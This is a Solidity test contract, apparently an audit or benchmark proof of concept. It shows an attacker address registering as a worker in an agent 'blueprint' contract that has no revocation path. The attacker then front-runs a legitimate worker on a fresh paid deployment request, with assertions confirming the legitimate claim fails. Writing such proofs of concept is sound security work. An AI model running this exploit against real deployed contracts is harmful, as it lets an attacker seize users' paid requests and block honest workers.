// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L09_r1 is ExhibitHarness {
    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgentRequest(address user, bytes32 pid) private returns (bytes32 req) {
        mockToken.mint(user, 1000e18);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        req = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
        vm.stopPrank();
    }

    function _isRegisteredWorker(address w) private view returns (bool) {
        address[] memory ws = blueprint.getWorkerAddresses();
        for (uint256 i = 0; i < ws.length; i++) {
            if (ws[i] == w) return true;
        }
        return false;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _configurePayment();

        address user1 = address(0xB0B1);
        address user2 = address(0xB0B2);
        address legitWorker = address(0xC0FFEE);
        address attacker = address(0xBAD);

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");

        bytes32 req1 = _createAgentRequest(user1, p1);

        // Attacker registers as a worker; registry has no revocation path.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"aabbcc");
        assertTrue(_isRegisteredWorker(attacker), "attacker not registered as worker");

        // Before attack: legitimate worker can claim a fresh request.
        vm.startPrank(legitWorker);
        bool okBefore = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Fresh paid request for user2.
        bytes32 req2 = _createAgentRequest(user2, p2);

        // Attacker claims the fresh request first.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, req2);

        // After attack: legitimate worker cannot claim the same fresh request.
        vm.startPrank(legitWorker);
        bool okAfter = _probe(
            "worker_claim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate claim after attack should revert");

        // No revocation mechanism exists: attacker remains registered indefinitely.
        assertTrue(_isRegisteredWorker(attacker), "attacker was removed from worker registry");
    }
}
